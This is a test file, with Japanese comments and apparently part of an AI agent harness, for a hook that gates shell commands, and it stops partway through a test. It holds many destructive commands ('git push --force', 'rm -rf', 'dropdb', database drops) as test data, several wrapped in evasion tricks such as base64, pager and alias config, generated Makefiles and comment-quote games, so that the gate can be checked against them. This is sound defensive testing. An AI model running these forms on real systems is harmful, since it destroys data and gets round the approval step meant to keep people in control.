// hook の関門のモジュール（tools/lib/command-gate.mjs と tools/lib/danger-words.mjs）。
// 確かめること: 関門で塞がる項目の題の形と見つかった反例が承認になる、日常の形は何もしない、
// 今の deny の試験の入力で語が見つからないのは無人の drive だけで止める語だけ、大きさの検査、規則と閉じた一覧の細部。
import assert from 'node:assert/strict';
import test from 'node:test';
import { existsSync, readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';
import { DATABRICKS_READ, LIMITS, MARKS, gateOf, gateOfShells, limitOf, scanCommand, sizeOf } from '../tools/lib/command-gate.mjs';
import { dangerOf } from '../tools/lib/danger-words.mjs';
import { TITLE_FORMS } from './fixtures/command-gate/title-forms.mjs';
import { DATABRICKS_HIDDEN, SUBCOMMAND_GUARDED } from './fixtures/command-gate/review-forms.mjs';

const ch = code => String.fromCharCode(code);
const EN_DASH = ch(0x2013), RIGHT_DOUBLE = ch(0x201D);
const PRODUCT = { frozen: [] };
const show = result => JSON.stringify({ action: result.action, kind: result.kind, limit: result.limit, groups: result.groups, marks: result.marks });
const label = (shell, text) => `[${shell}] ${JSON.stringify(text.length > 300 ? `${text.slice(0, 300)}…（${text.length} 字）` : text)}`;
// 承認（対話では ask、無人では deny）になることを確かめる。certain が真の大きさの打ち切りは対話でも deny。
function assertGated(shell, text, { product = null, interactive = 'ask' } = {}) {
  const talk = gateOf(text, { shell, product });
  assert.equal(talk.action, interactive, `${label(shell, text)} の対話の判定 → ${show(talk)}`);
  assert.ok(talk.groups.length > 0 || talk.oversize, `${label(shell, text)} に危険な語の組が無い → ${show(talk)}`);
  assert.match(talk.reason ?? '', talk.oversize ? /長すぎて判定できない。分けて実行する/ : /分けて単純な形で書き直せば自動で判定できます/, `${label(shell, text)} の理由の文`);
  const alone = gateOf(text, { shell, product, unattended: true });
  assert.equal(alone.action, 'deny', `${label(shell, text)} の無人の判定 → ${show(alone)}`);
}
function assertNone(shell, text, { product = null } = {}) {
  for (const unattended of [false, true]) {
    const result = gateOf(text, { shell, product, unattended });
    assert.equal(result.action, 'none', `${label(shell, text)}（unattended: ${unattended}）→ ${show(result)}`);
  }
}

// ---- 設計の仕分けの表で「関門で塞がる」39 件の題の形 ----
// 表は tests/fixtures/command-gate/title-forms.mjs（hook の試験 tests/hook-gate.test.mjs と共有する）。

test('関門で塞がる 39 件の項目の題の形が、対話では ask・無人では deny になる', () => {
  const items = new Set(TITLE_FORMS.map(([item]) => item));
  assert.equal(items.size, 39, '題の形の項目の数');
  for (const [, shell, text, product] of TITLE_FORMS) assertGated(shell, text, { product: product ? PRODUCT : null });
});

test('直接の databricks -FilePath x apps deploy a は読み切れる形なので関門では何もしない（今の細かい判定の範囲）', () => {
  // 印の無い形は、設計の方式（危険な語の組と読み切れない印の両方）では承認にならない。databricks の旗の読み方は今の判定（レーン B）で直す。
  // 設計の基準 (2)。この形は関門では閉じない。
  const result = gateOf('databricks -FilePath x apps deploy a', { shell: 'powershell' });
  assert.equal(result.action, 'none', show(result));
  assert.ok(result.groups.some(group => group.id === 'databricks'), show(result));
  assert.deepEqual(result.marks, []);
});

test('題のままの deno eval "Deno.writeTextFileSync(\'x\',\'\')" は管理ファイルの名前が無いので組が無く、何もしない', () => {
  // 印（インタプリタへの文字列）は付くが、管理ファイルの組は守る場所か管理ファイルの名前が要る。'x' はどちらでもないので組が無いのが正しい。
  for (const product of [null, PRODUCT]) {
    const result = gateOf(`deno eval "Deno.writeTextFileSync('x','')"`, { product });
    assert.equal(result.action, 'none', show(result));
    assert.deepEqual(result.groups, [], show(result));
  }
});

// ---- 試作の証拠 cases-output.txt の 77 件（ASK）と日常の 15 件 ----
const EVIDENCE_ASK = [
  ['bash', "python - <<'EOF'\nimport os\nos.system('git push --force')\nEOF"],
  ['bash', `echo "\${x:-"'"}"; git push --force; echo "'"`],
  ['bash', `git push ${EN_DASH}${EN_DASH}force`],
  ['bash', 'echo git push --force | sh'],
  ['bash', 'f() { rm "$@"; }; f harness/router.json'],
  ['powershell', '@(git push --force)'],
  ['powershell', '@{a = git push --force}'],
  ['bash', 'false && cd apps; npm run deploy'],
  ['bash', 'cd apps || npm run deploy'],
  ['bash', 'npx -c "git push --force"'],
  ['cmd', "echo 'a & databricks bundle deploy -t prod & '"],
  ['powershell', "Start-Process git '-c x.y=1 push origin main'"],
  ['bash', "git -c alias.x='reset --hard' x"],
  ['bash', 'cd harness; popd; rm router.json'],
  ['bash', 'mv apps q; cd q; npm run deploy'],
  ['bash', 'npm -w apps/x run deploy'],
  ['cmd', 'if 1==1 @npm run deploy'],
  ['bash', 'sudo -R / git push --force'],
  ['bash', 'git -c core.fsmonitor="rm -rf tools" status'],
  ['bash', 'git -c core.pager="git push --force origin main" log'],
  ['bash', 'git config core.fsmonitor "rm -rf tools"'],
  ['bash', 'git config alias.st "!git push --force origin main"'],
  ['bash', `concurrently "g''it push --force origin main"`],
  ['bash', `npm-run-all "g''it push --force origin main"`],
  ['bash', 'git difftool -y -x "git push --force origin main" HEAD'],
  ['bash', 'git fetch --upload-pack="git push --force origin main" origin'],
  ['bash', 'make --eval="all: ; git push --force" all'],
  ['bash', 'CDPATH=other cd apps && npm run deploy'],
  ['cmd', 'cd.. & npm run deploy'],
  ['cmd', 'cd=apps & npm run deploy'],
  ['powershell', 'cd.. ; npm run deploy'],
  ['bash', 'cd /tmp/apps && npm run release'],
  ['powershell', 'Remove-Item //localhost/C$/p/harness/router.json'],
  ['powershell', `Write-Output "abc${RIGHT_DOUBLE} ; git push --force origin main ; ${RIGHT_DOUBLE}def"`],
  ['bash', 'git rebase --exec "git push --force origin main" main'],
  ['bash', `rails db:drop:all${'; true'.repeat(250)}`, 'deny'],
  ['bash', 'git config pager.log "git push --force origin main"'],
  ['bash', 'git config merge.x.driver "rm -rf tools"'],
  ['bash', 'git config set alias.st "!git push --force origin main"'],
  ['bash', 'git config --file .git/config core.pager "git push --force"'],
  ['bash', 'vim -c "!git push --force origin main" -c q x'],
  ['bash', 'echo "git push --force origin main" | at now'],
  ['bash', 'echo "git push --force origin main" | crontab -'],
  ['bash', 'echo "git push --force origin main" > x.sh && ./x.sh'],
  ['bash', "printf 'x:\\n\\tgit push --force origin main' | make -f -"],
  ['bash', "cat <<'EOF' | at now\ngit push --force origin main\nEOF"],
  ['bash', "cat <<'EOF' | sh\ngit push --force origin main\nEOF"],
  ['powershell', 'Write-Output "git push --force origin main" | Out-File x.ps1; ./x.ps1'],
  ['bash', 'git commit $(echo LS1uby12ZXJpZnk= | base64 -d) -m x'],
  ['bash', 'git pull $F origin main'],
  ['bash', 'npm run deploy -ws'],
  ['bash', 'npm run deploy --workspaces'],
  ['bash', 'pnpm -m run deploy'],
  ['bash', 'turbo run deploy'],
  ['bash', 'nx run-many -t deploy'],
  ['bash', 'lerna run deploy'],
  ['powershell', 'Write-Output "a`" x" ; git push --force origin main ; "y"'],
  ['bash', 'tmux new-session -d "git push --force origin main"'],
  ['bash', 'chronic git push --force origin main'],
  ['bash', 'tmux new-session -d "npm run release"'],
  ['bash', 'chronic npm run release'],
  ['powershell', 'Write-Output "git push --force origin main" | Format-Table @{e={& ([scriptblock]::Create($_))}}'],
  ['powershell', 'Write-Output "git push --force origin main" | Sort-Object {iex $_}'],
  ['bash', 'echo "git push --force origin main" | sort -S 1 --compress-program=sh'],
  ['bash', 'ag --pager "git push --force origin main; cat" foo'],
  ['bash', 'rg --pre ./x.sh "git push --force" .'],
  ['bash', 'echo "x: ; git push --force origin main" > Makefile && make x'],
  ['bash', "printf 'x:\\n\\tgit push --force origin main\\n' > Makefile && make x"],
  ['bash', "cat > Makefile <<'EOF'\nx:\n\tgit push --force origin main\nEOF\nmake x"],
  ['bash', 'echo "git push --force origin main" > x.sh && bash "x.sh"'],
  ['cmd', 'echo git push --force origin main > x.bat & x.bat'],
  ['powershell', 'Write-Output "git push --force origin main" > x.ps1; pwsh -File "x.ps1"'],
  ['bash', 'git status; chronic git push --force origin main'],
  ['bash', 'git status && poetry run git push --force origin main'],
  ['bash', 'rm a.txt; chronic rm -rf tools'],
  ['bash', 'chronic dropdb x'],
  ['bash', 'git config fetch.prune true && git fetch origin main:main'],
];
const EVERYDAY = [
  ['bash', "git commit -m \"$(cat <<'EOF'\nfix: git push --force を止める\n\nCo-Authored-By: x\nEOF\n)\""],
  ['bash', "cat > a.py <<'EOF'\nimport os\nos.system('rm -rf build')\nEOF"],
  ['bash', 'git push origin main'],
  ['bash', 'cd apps && npm run deploy'],
  ['bash', 'npm test 2>&1 | tail -20'],
  ['bash', 'rm -rf node_modules && npm ci'],
  ['powershell', 'Get-Content a.txt -Encoding utf8 | Select-Object -First 5'],
  ['bash', 'git log --oneline -5; git status --short'],
  ['bash', 'git config user.email a@example.com'],
  ['bash', 'git config --get user.name'],
  ['bash', 'npm --prefix apps/x run test -- --watch=false'],
  ['bash', 'echo "done" > notes.txt'],
  ['bash', 'node scripts/item.mjs set HM-1 --note "git push --force を止めた"'],
  ['bash', 'grep -n "rm -rf\\|git push --force" tools/x.mjs'],
  ['bash', 'gh pr create --title "x" --body "git push --force の扱い"'],
];

test('試作の証拠で ASK になった 77 件（見つかった反例を含む）が、対話では ask・無人では deny になる', () => {
  assert.equal(EVIDENCE_ASK.length, 77);
  // rails db:drop:all に ; true を 250 個足した形は大きさの上限の外で、確実な組（db）が見えるので対話でも deny（設計の方式の 1）。
  for (const [shell, text, interactive] of EVIDENCE_ASK) assertGated(shell, text, { interactive: interactive ?? 'ask' });
});

test('試作の証拠で ASK にならなかった日常の形 15 件は、対話でも無人でも何もしない', () => {
  assert.equal(EVERYDAY.length, 15);
  for (const [shell, text] of EVERYDAY) assertNone(shell, text);
});

test('日常の形は案件（管理ファイルの組を当てる時）でも何もしない', () => {
  for (const [shell, text] of EVERYDAY) assertNone(shell, text, { product: PRODUCT });
});

test('移行ツールの全消去と gh の強制の語が関門の表にある（DB の全消去・GitHub）', () => {
  const ids = (text, shell = 'bash') => dangerOf(text, { shell }).groups.map(group => group.id);
  for (const text of ['flyway clean', 'liquibase dropAll', 'goose reset', 'migrate -database "$DB" drop -f', 'sqlx database drop', 'sqlx database reset', 'diesel database reset']) {
    assert.ok(ids(text).includes('db'), `${text} → ${ids(text)}`);
    assertGated('bash', `chronic ${text}`);
  }
  for (const text of ['gh pr checkout 12 --force', 'gh repo sync --force']) {
    const groups = dangerOf(text).groups;
    assert.ok(groups.some(group => group.id === 'gh' && group.certain), `${text} → ${JSON.stringify(groups)}`);
    assertGated('bash', `chronic ${text}`);
  }
});

// gh の既定の別名 co（pr checkout）も gh の行の語にする。起点（anchors）は gh のまま広げない。
test('包んだ gh co 12 --force は確実な組になり、対話では ask・無人では deny（印の無い直接の形は何もしない）', () => {
  for (const text of ['gh co 12 --force', 'gh co -f 12']) {
    const groups = dangerOf(text).groups;
    assert.ok(groups.some(group => group.id === 'gh' && group.certain), `${text} → ${JSON.stringify(groups)}`);
    for (const shell of ['bash', 'powershell']) assertGated(shell, `chronic ${text}`);
  }
  // 印の無い直接の形は関門では何もしない（今の判定が止める）。
  for (const text of ['gh co 12 --force', 'gh pr checkout 12 --force', 'gh repo sync --force', 'gh co 12', 'gh pr list']) assertNone('bash', text);
});

test('移行ツールの全消去で足した形（goose down-to 0・migrate down -all・diesel の --all・dbmate・Atlas・Maven・Gradle）が関門の表にあり、普段の形は組にならない', () => {
  const ids = (text, shell = 'bash') => dangerOf(text, { shell }).groups.map(group => group.id);
  const added = ['goose -dir m postgres x down-to 0', 'migrate -path m -database x down -all', 'migrate -database x down --all', 'diesel migration redo --all',
    'diesel migration revert -a', 'dbmate drop', 'dbmate -u x drop', 'atlas schema clean -u x', 'mvn flyway:clean', './mvnw liquibase:dropAll',
    'mvn org.flywaydb:flyway-maven-plugin:10.0.0:clean', 'mvn flyway:clean@local', 'mvn liquibase:dropAll@dev', 'gradle flywayClean', './gradlew :db:flywayClean'];
  for (const text of added) {
    assert.ok(ids(text).includes('db'), `${text} → ${ids(text)}`);
    for (const shell of ['bash', 'powershell']) assertGated(shell, `chronic ${text}`);
  }
  // 移行の適用・状態の表示・1 つ戻す形と、ビルドの clean は db の組にならない（包んでも関門では何もしない）。
  const everyday = ['flyway migrate', 'flyway info', 'liquibase update', 'goose up', 'goose status', 'goose down', 'goose down-to 20240101000000',
    'migrate -path m -database x up', 'migrate -database x down 1', 'sqlx migrate run', 'diesel migration run', 'diesel migration redo', 'dbmate up', 'dbmate down',
    'atlas schema apply -u x', 'mvn clean install', 'mvn flyway:migrate', 'gradle clean build', './gradlew flywayMigrate'];
  for (const text of everyday) {
    assert.ok(!ids(text).includes('db'), `${text} → ${ids(text)}`);
    assertNone('bash', text);
    assertNone('bash', `chronic ${text}`);
  }
  // Gradle の -x・--exclude-task の値は除くタスクなので、関門でも組にしない（直接でも包んでも何もしない）。
  for (const text of ['gradle build -x flywayClean', './gradlew build --exclude-task flywayClean']) {
    assertNone('bash', text);
    assertNone('bash', `chronic ${text}`);
  }
});

// mvn・gradle・dbmate・atlas を db の組の起点（規則 1 で段の先頭と比べる名前）にすると、
// その段の db の語が印にならず、承認に回すべき「ビルド道具の引数に別の DB の全消去を書いた形」が何もしなくなる。
// 起点にはせず、語の組だけで拾う。最終の判定（hook-policy の policyJudgment）は tests/hook-gate.test.mjs で確かめる。
const BUILD_TOOL_HOSTED_RESETS = ['mvn exec:exec -Dexec.executable=dropdb -Dexec.args=app_dev', 'mvn exec:exec -Dexec.executable=flyway -Dexec.args=clean',
  './mvnw exec:exec -Dexec.executable=goose -Dexec.args=reset', 'mvn exec:exec -Dexec.executable=rails -Dexec.args=db:drop', 'mvn exec:exec -Dexec.executable=mysqladmin -Dexec.args=drop',
  'gradle exec -Pcmd=dropdb', 'dbmate dropdb x', 'atlas rails db:drop'];

test('ビルド道具・dbmate・atlas の引数に書いた DB の全消去は、対話では ask・無人では deny（起点にしない）', () => {
  for (const shell of ['bash', 'powershell']) for (const text of BUILD_TOOL_HOSTED_RESETS) assertGated(shell, text);
});

// Gradle の -x の除外を、語を小文字にしてから・道具を見ずに当てていたので、Maven の -X（デバッグの旗）の後ろの
// flyway:clean も除いていた。除くのは、その語の前の最も近いビルド道具が gradle・gradlew の時の -x（小文字だけ）と --exclude-task だけ。
const MAVEN_DEBUG_RESETS = ['mvn exec:exec -Dexec.executable=mvn -Dexec.args=-X,flyway:clean', "mvn exec:exec -Dexec.executable=mvn -Dexec.args='-X flyway:clean'",
  "gradle run --args='mvn -X flyway:clean'"];

test('Maven の -X の後ろの全消去は除かず、Gradle の -x・--exclude-task の値だけを除く', () => {
  for (const shell of ['bash', 'powershell']) for (const text of MAVEN_DEBUG_RESETS) assertGated(shell, text);
  // 除くタスクと同じ名前を別に実行する形・-x の値が別のタスクの形は組にする（包めば承認に回る）。
  for (const text of ['gradle -x flywayClean flywayClean', './gradlew --exclude-task=flywayClean flywayClean', 'gradle -x build flywayClean', 'gradle build -X flywayClean',
    'gradlew.bat build --exclude-task flywayClean flywayClean']) {
    assert.ok(dangerOf(text).groups.some(group => group.id === 'db'), text);
    assertGated('bash', `chronic ${text}`);
  }
  // Gradle の除くタスクだけの形は、直接でも包んでも何もしない（gradlew.bat・大文字の名前の道具でも）。
  for (const text of ['gradle build -x flywayClean', './gradlew build --exclude-task flywayClean', 'gradlew.bat build -x flywayClean', 'GRADLE build -x :db:flywayClean']) {
    assertNone('bash', text);
    assertNone('bash', `chronic ${text}`);
  }
});

// ---- 規則と閉じた一覧の細部 ----
test('規則 1・2 に当たる時は、ランナーの名前だけで組とみなす（別名・組込みでない名前）', () => {
  for (const text of ['tmux new-session -d "npm rum release"', 'tmux new-session -d "yarn release"', 'chronic yarn release', 'chronic npm stop',
    'chronic pnpm stop', 'chronic bun release', 'chronic npm urn release', 'chronic npm tst', 'chronic npm install-test', 'tmux new-session -d "bun x release"']) assertGated('bash', text);
  // 読み切れる形のランナーの呼び出しは今の判定に任せる（何もしない）。
  for (const text of ['npm run build', 'yarn test', 'pnpm install', 'bun test', 'npm ci']) assertNone('bash', text);
});

test('道具と旗の閉じた一覧の引数は素の語だけ。( ) $ ` @ <( >( を含めば一覧の外、-Property の値は名前だけ', () => {
  for (const text of ['$sb = {. ([scriptblock]::Create($_))}; Write-Output "git push origin +main" | Sort-Object -Property $sb',
    "Write-Output \"git push origin +main\" | Sort-Object -Property ([scriptblock]::Create('git push origin +main'))",
    'Write-Output (git push origin +main)', 'Write-Output @(git push origin +main)', 'Write-Output "git push origin +main" | Sort-Object -Property a$b']) assertGated('powershell', text);
  for (const text of ['echo <(git push origin +main)', 'echo <(dropdb prod)', 'echo `git push origin +main`']) assertGated('bash', text);
  // 名前だけの -Property は一覧の中（データの位置のまま）。
  assertNone('powershell', 'Write-Output "git push origin +main" | Sort-Object -Property Name,Length');
});

test('リダイレクトの行き先が素のパスでなければ（>( <(）出力は外へ流れる', () => {
  assertGated('bash', 'echo "git push origin +main" > >(sh)');
  assertGated('bash', 'echo "dropdb prod" > >(bash)');
  assert.equal(scanCommand('echo "git push origin +main" > >(sh)').flowsOut, true);
  assert.equal(scanCommand('echo "git push origin +main" > out.txt').flowsOut, false);
});

test('cmd で書いた後に許すのは組込みの dir・echo・type だけ（書き込み先の名前のプログラムが先に探される）', () => {
  for (const text of ['echo git push origin +main > findstr.bat & findstr x a.txt', 'echo dropdb prod > true.bat & true', 'echo git push --force > sort.bat & sort a.txt']) assertGated('cmd', text);
  assert.equal(scanCommand('echo git push origin +main > a.txt & type a.txt', { shell: 'cmd' }).flowsOut, false);
  assertNone('cmd', 'echo git push origin +main > a.txt & type a.txt');
});

test('- で始まる引用はデータにせず、文言の旗は下位コマンドごとに閉じる', () => {
  assertGated('bash', 'git fetch -m "--upload-pack=git push --force origin main" origin');
  assertGated('bash', 'git fetch -m "--upload-pack=dropdb prod" origin');
  // 文言の旗の値が - で始まる時はデータにしない。
  assert.deepEqual(scanCommand('git commit -m "--no-verify" x').dataSpans, []);
  // 文言の旗の持ち主でない下位コマンド（git log・gh api）の -m・--title はデータにしない。
  assert.deepEqual(scanCommand('git log -m "rm -rf x"').dataSpans, []);
  assert.deepEqual(scanCommand('gh api --title "rm -rf x"').dataSpans, []);
  for (const text of ['git commit -m "git push --force の扱い"', 'git tag -a v1 -m "git reset --hard"', 'git merge --message "rm -rf x" topic', 'git notes add -m "git push --force"',
    'git stash push -m "git clean -fdx"', 'gh issue create --title "x" --body "rm -rf tools"', 'gh release create v1 --title "git push --force"']) assertNone('bash', text);
});

test('npm run release に ; true を 250 個足した入力は、大きさの上限の外で確実な組が見えるので対話でも deny', () => {
  const text = `npm run release${'; true'.repeat(250)}`;
  const result = gateOf(text);
  assert.equal(result.action, 'deny', show(result));
  assert.equal(result.oversize, true);
  assert.equal(result.limit, 'segments');
  assert.equal(result.certain, true);
  assert.ok(result.groups.some(group => group.id === 'script' && group.certain), show(result));
  assert.equal(gateOf(text, { unattended: true }).action, 'deny');
  // 確実な組の無い長い入力は対話では ask。
  assert.equal(gateOf(`git status${'; true'.repeat(250)}`).action, 'ask');
});

test('文言の旗の持ち主のインタプリタは node・python・python3・py・deno・bun に閉じ、第 1 引数が実行するファイルの時だけ', () => {
  for (const program of ['node scripts/item.mjs', 'python tools/x.py', 'python3 x.py', 'py x.py', 'deno x.ts', 'bun scripts/x.mts', 'node ./tools/harness.mjs', 'node x.cjs', 'node x.js', 'deno x.mts']) {
    assertNone('bash', `${program} set --note "git push --force を止めた"`);
  }
  for (const text of ['ruby scripts/x.rb --note "git push --force"', 'perl x.pl --note "git push --force"', 'php x.php --summary "rm -rf tools"',
    'bun x cowsay --note "git push --force"', 'deno eval x --note "git push --force"', 'node --require x scripts/a.mjs --note "git push --force"', 'node -r x.mjs --note "git push --force"']) assertGated('bash', text);
});

test('試作の粗さ: ヒアドキュメントは最初の区切りの行で終わり、$( ) の本文の後に別のコマンドが続けば置換・展開に数える', () => {
  assertGated('bash', "git commit -m \"$(cat <<'EOF'\nfix\nEOF\ngit push --force\nEOF\n)\"");
  assertGated('bash', "cat <<'EOF' > a.txt\nhello\nEOF\ngit push --force; echo $HOME");
  assertNone('bash', "git commit -m \"$(cat <<'EOF'\nfix: rm -rf と git push --force\nEOF\n)\" && git push origin main");
  // sed の式は行の範囲と p・d だけ（1e/bin/sh をパスとして通さない）。
  assertGated('bash', 'echo "git push --force" | sed 1e/bin/sh');
  assertGated('bash', "echo \"git push --force\" | sed -n '1p'");
  assertNone('bash', 'echo "git push --force" | sed -n 1,25p');
  // 試作の --objective は設計の文言の旗に無い。
  assertGated('bash', 'node tools/harness.mjs session start --objective "git push --force"');
});

// ---- 印の閉じた一覧 ----
test('印: 読み切れる形は印を付けず、一覧の外の書き方に印を付ける', () => {
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
  assert.deepEqual([...marks('cd apps && npm run deploy')], []);
  assert.deepEqual([...marks('NODE_ENV=production npm run build')], []);
  assert.deepEqual([...marks('git -C apps/x status')], []);
  assert.deepEqual([...marks('cd /c/projects/x && npm test')], []);
  assert.deepEqual([...marks('cd /d apps & npm run deploy', 'cmd')], []);
  assert.ok(marks('GIT_DIR=x git status').has(MARKS.assignment));
  assert.ok(marks('NODE_ENV=$X npm run build').has(MARKS.assignment));
  assert.ok(marks('export NODE_OPTIONS=--require=x').has(MARKS.assignment));
  assert.ok(marks('cd /tmp && npm test').has(MARKS.place));
  assert.ok(marks('cd ~ && npm test').has(MARKS.place));
  assert.ok(marks('cd a b && npm test').has(MARKS.place));
  assert.ok(marks('git config --global core.editor vim').has(MARKS.config));
  assert.ok(marks('git -c x=1 status').has(MARKS.config));
  assert.ok(!marks('git config user.name x').has(MARKS.config));
  assert.ok(marks('npm exec x').has(MARKS.runner));
  assert.ok(marks('npm run deploy --workspace x').has(MARKS.runner));
  assert.ok(!marks('npm run --silent --if-present test -- --watch').has(MARKS.runner));
  assert.ok(marks('a & b').has(MARKS.background));
  assert.ok(!marks('a & b', 'cmd').has(MARKS.background));
  assert.ok(marks('echo a^&b', 'cmd').has(MARKS.escape));
  assert.ok(marks("echo 'x'", 'cmd').has(MARKS.cmd));
  assert.ok(marks('@echo off', 'cmd').has(MARKS.cmd));
  assert.ok(marks('echo %PATH%', 'cmd').has(MARKS.expansion));
  assert.ok(marks('echo $env:PATH', 'powershell').has(MARKS.expansion));
  assert.ok(marks("echo $'x'").has(MARKS.quote));
  assert.ok(marks('echo "x').has(MARKS.quote));
  assert.ok(marks('cat //host/share/x').has(MARKS.remote));
  assert.ok(!marks('curl https://example.com/x').has(MARKS.remote));
  assert.ok(marks(`ls ${ch(0xFF41)}`).has(MARKS.drift));
  assert.ok(marks(`echo a${ch(0x200B)}b`).has(MARKS.drift));
  // 文字の揺れは引用の外と、空白を含まない引用だけで見る（空白を含む文言の日本語は数えない）。
  assert.ok(!marks('git commit -m "日本語 の文言"').has(MARKS.drift));
  assert.ok(marks('git commit -m "日本語の文言"').has(MARKS.drift));
  assert.ok(marks("python - <<'EOF'\nx\nEOF").has(MARKS.heredoc));
  assert.ok(marks('node -e "x"').has(MARKS.inline));
  assert.ok(marks('for x in a; do echo $x; done').has(MARKS.control));
});

test('印: ヒアドキュメントの本文は実行しない受け手（cat・tee・git commit -F -）へ渡し、出力が流れない時だけデータ', () => {
  const body = "\ngit push --force\nEOF";
  assertNone('bash', `cat <<'EOF' > notes.txt${body}`);
  assertNone('bash', `tee notes.txt <<'EOF'${body}`);
  assertNone('bash', `git commit -F - <<'EOF'${body}`);
  assertGated('bash', `cat <<EOF > notes.txt${body}`);
  assertGated('bash', `psql <<'EOF'${body}`);
  assertGated('bash', `cat <<'EOF' | bash${body}`);
  assertGated('bash', `cat > x.sh <<'EOF'${body}\nbash x.sh`);
});

// ---- コメント・tee・閉じた一覧・ランナーの起点 ----
test('語の頭の #（コメント）は印にし、コメントの中の引用符で引用の境目をずらしても関門を外せない', () => {
  // 試作の証拠の ASK の形を、コメントの中の引用で包んだ形（今の判定も通す形を含む）。
  const payloads = ['git config fetch.prune true && git fetch origin main:main', 'chronic npm run release', "tmux new-session -d 'npm run release'",
    "vim -c '!git push --force origin main' -c q x", 'chronic npm stop', 'chronic yarn release', 'git push --force origin main'];
  for (const payload of payloads) for (const quote of ['"', "'"]) {
    if (payload.includes(quote)) continue;
    assertGated('bash', `echo hi # ${quote}\n${payload}\n# ${quote}`);
    assertGated('bash', `echo hi #${quote}\n${payload}\n#${quote}`);
  }
  assertGated('bash', "grep -n x a.txt # '\nchronic dropdb prod\n# '");
  assertGated('powershell', 'Write-Output hi # "\nchronic git push --force origin main\n# "');
  assertGated('powershell', "Write-Output hi # '\nchronic git push --force origin main\n# '");
  assertGated('powershell', 'Write-Output hi <# "\n#> ; chronic git push --force origin main ; <# "\n#>');
  assertGated('cmd', 'rem "\nchronic git push --force origin main & rem "');
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
  assert.ok(marks('echo hi # x').has(MARKS.comment));
  assert.ok(marks('Write-Output hi # x', 'powershell').has(MARKS.comment));
  assert.ok(marks('Write-Output hi <# x #>', 'powershell').has(MARKS.comment));
  assert.ok(marks('rem x', 'cmd').has(MARKS.comment));
  assert.ok(marks(':: x', 'cmd').has(MARKS.comment));
  // 語の途中の #・引用の中の #・$#・${#x} はコメントではない。
  for (const text of ['echo a#b', "echo '# x'", 'echo "# x"', 'echo $#', 'echo ${#x}']) assert.ok(!marks(text).has(MARKS.comment), text);
  // コメントの入力ではデータの位置を作らない。
  assert.deepEqual(scanCommand('echo hi # "\ngit push --force origin main\n# "').dataSpans, []);
});

test('tee（Tee-Object など）が引数のファイルへ書いた後に一覧の外のプログラムが走れば、ヒアドキュメントの本文はデータにしない', () => {
  for (const text of ["tee x.sh <<'EOF'\ngit push --force origin main\nEOF\nbash x.sh", "tee Makefile <<'EOF'\nx:\n\tgit push --force origin main\nEOF\nmake x",
    "tee x.sh <<'EOF'\nchronic dropdb prod\nEOF\nbash x.sh", "tee x.sh <<'EOF'\ngit push --force origin main\nEOF\n./x.sh",
    "tee -a x.sh <<'EOF'\ngit push --force origin main\nEOF\n./x.sh", "tee x.sh <<'EOF' >/dev/null\ndropdb prod\nEOF\nsh x.sh",
    "/usr/bin/tee x.sh <<'EOF'\ndropdb prod\nEOF\n./x.sh"]) assertGated('bash', text);
  for (const text of ["Write-Output 'git push --force origin main' | Tee-Object -FilePath x.ps1; ./x.ps1", "Out-File -FilePath x.ps1 -InputObject 'git push --force origin main'; ./x.ps1",
    "Set-Content x.ps1 'git push --force origin main'; & ./x.ps1", 'Set-Content x.ps1 dropdb; ./x.ps1']) assertGated('powershell', text);
  assert.equal(scanCommand("tee x.sh <<'EOF'\ngit push --force\nEOF\n./x.sh").flowsOut, true);
  // 書いた後に閉じた一覧の中のプログラムだけが走る形は、本文をデータのままにする。
  assertNone('bash', "tee notes.txt <<'EOF'\ngit push --force\nEOF\ncat notes.txt");
  assertNone('bash', "tee notes.txt <<'EOF'\ngit push --force\nEOF");
});

test('閉じた一覧（書いた後に走ってよいプログラム・道具・パイプの受け手）は、パスの区切りと拡張子の無い素の名前だけ', () => {
  for (const text of ["Write-Output 'git push --force origin main' > echo.ps1; ./echo.ps1", "Write-Output 'dropdb prod' > echo.ps1; ./echo.ps1",
    "Write-Output 'git push --force origin main' > pwd.ps1; ./pwd.ps1", "Write-Output 'git push --force origin main' > Write-Output.ps1; ./Write-Output.ps1",
    "Write-Output 'git push --force origin main' > ls.ps1; .\\ls.ps1"]) assertGated('powershell', text);
  for (const text of ["printf '#!/bin/sh\\ngit push --force origin main' > grep.sh && ./grep.sh x", 'echo "git push --force origin main" > true.sh && ./true.sh',
    'echo "git push --force origin main" > grep && ./grep x a', 'echo "dropdb prod" | ./grep.sh x', 'echo "dropdb prod" | /tmp/x/grep x']) assertGated('bash', text);
  assertGated('cmd', 'echo git push --force origin main > echo.bat & echo.bat');
  const bare = text => scanCommand(text).segments.map(segment => segment.bare);
  assert.deepEqual(bare('grep x a; ./grep x a; /usr/bin/grep x a; grep.sh x'), [true, false, false, false]);
  assert.deepEqual(scanCommand('Write-Output x; C:\\bin\\echo.exe x; ./Write-Output.ps1 x', { shell: 'powershell' }).segments.map(segment => segment.bare), [true, false, false]);
  // 素の名前の道具は一覧の中のまま。
  assertNone('bash', 'echo "git push --force" > notes.txt && grep -n push notes.txt');
});

test('スクリプトのランナーの組の起点はランナーだけで、インタプリタの後ろのランナーは規則 1 に当たる', () => {
  for (const text of ['node scripts/x.mjs npm run deploy', 'python tools/x.py npm run deploy', 'deno run x.ts yarn release', 'node ./run.mjs npm run release',
    'node x.mjs mysql drop database prod', 'python x.py psql drop table x']) assertGated('bash', text);
  // 本番向けの配備スクリプトの名前は、インタプリタを起点にする別の組（読み切れる形は今の判定に任せる）。
  assertNone('bash', 'node release.mjs release:production');
  assertNone('bash', 'npm run deploy:prod');
});

// ---- PowerShell のコメントと --%・インタプリタ・bun・文言の旗・普通の語でもあるランナー ----
test('PowerShell では閉じた引用・) の直後の #（空白なし）もコメントの印にし、引用の境目を信じない', () => {
  // PowerShell の Parser では 'x'#" の #" が Comment になる（"x"#・(1)#・'y'#・;# も同じ）。字句は Parser の Tokenize で確かめた（実行はしない）。
  for (const text of ["Write-Output 'x'#\"\ngit push --force origin main\nWrite-Output 'x'#\"", "Write-Output \"x\"#\"\ngit push --force origin main\nWrite-Output \"x\"#\"",
    "git commit -m 'x'#\"\ngit push --force origin main\ngit commit -m 'x'#\"", "Write-Output 'x'#'\nRemove-Item -Recurse -Force tools\nWrite-Output 'x'#'",
    "git commit -m \"x\"#'\ngit push --force origin main\ngit commit -m \"x\"#'", "Write-Output (1)#\"\ngit push --force origin main\n#\"",
